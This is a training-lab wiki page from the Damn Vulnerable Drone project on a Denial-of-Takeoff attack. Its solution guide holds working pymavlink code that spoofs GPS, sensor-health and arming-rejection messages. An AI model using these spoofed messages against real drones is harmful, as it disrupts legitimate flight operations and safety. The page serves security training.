<i>Preventing a drone from arming or initiating takeoff by interfering with pre-flight checks or system status reporting.</i>

[Damn Vulnerable Drone](/nicholasaleks/Damn-Vulnerable-Drone) > [Attack Scenarios](/nicholasaleks/Damn-Vulnerable-Drone/wiki/Attack-Scenarios) > Denial of Service > Denial-of-Takeoff

# Description

A Denial-of-Takeoff attack involves interfering with the drone's ability to complete pre-arm checks or pass required system validations that occur before arming. MAVLink-based drones validate sensor states (GPS lock, battery voltage, RC signal, EKF health, etc.) before allowing motors to spin. By exploiting these dependencies — through spoofed or malformed messages — an attacker can deny takeoff without needing to interfere once airborne.

This type of attack is low-risk and stealthy, and may be ideal in protest scenarios, soft kill missions, or field environments where denying flight is more important than crashing the aircraft.

# Resources

*Currently none provided — documentation will be added later.*

---

<details>
<summary><strong>⚠️ Solution Guide</strong></summary>

<h3>Approach 1: GPS Glitch Injection</h3>
<p>Send MAVLink messages that simulate GPS errors, tricking the drone into believing it has insufficient satellite coverage or unreliable GPS fix.</p>

<pre><code class="code mb-3 mt-3">from pymavlink import mavutil

master = mavutil.mavlink_connection('tcp:10.13.0.3:5760')
master.wait_heartbeat()

# Inject fake GPS fix (fix_type = 0 or 1 means no usable fix)
master.mav.gps_raw_int_send(
    time_usec=0,
    fix_type=1,
    lat=0,
    lon=0,
    alt=0,
    eph=1000,
    epv=1000,
    vel=0,
    cog=0,
    satellites_visible=0
)
</code></pre>

<p>This will prevent arming due to the autopilot rejecting bad GPS quality.</p>

---

<h3>Approach 2: Sensor Health Corruption via SYS_STATUS</h3>
<p>Send a <code>SYS_STATUS</code> message indicating that onboard sensors are unhealthy.</p>

<pre><code class="code mb-3 mt-3">master.mav.sys_status_send(
    onboard_control_sensors_present=0xFFFFFFFF,
    onboard_control_sensors_enabled=0xFFFFFFFF,
    onboard_control_sensors_health=0x00000000,  # All sensors marked as unhealthy
    load=500,
    voltage_battery=12000,
    current_battery=100,
    battery_remaining=90,
    drop_rate_comm=0,
    errors_comm=0,
    errors_count1=1,
    errors_count2=1,
    errors_count3=1,
    errors_count4=1
)
</code></pre>

---

<h3>Approach 3: Arming Refusal via MAV_RESULT_FAILED</h3>
<p>Monitor for an arming request and respond with a spoofed <code>COMMAND_ACK</code> with <code>MAV_RESULT_FAILED</code>.</p>

<pre><code class="code mb-3 mt-3">master.mav.command_ack_send(
    command=mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
    result=mavutil.mavlink.MAV_RESULT_FAILED
)
</code></pre>

<p>This mimics a rejection of the arming request by some onboard system.</p>

---

<h3>Monitor Effects</h3>
<p>Attempt to arm the drone via QGroundControl. If the spoofed messages are effective, the GCS will display:</p>
<ul>
  <li>"Pre-Arm: GPS fix required"</li>
  <li>"Pre-Arm: Sensor calibration failed"</li>
  <li>"Command rejected by component"</li>
</ul>

<p>The drone will be unable to arm or take off as long as spoofed failures persist.</p>

---

<h3>Recovery</h3>
<p>To restore normal operation:</p>
<ul>
  <li>Stop sending spoofed messages</li>
  <li>Reboot the autopilot and ensure valid telemetry is received</li>
</ul>

</details>
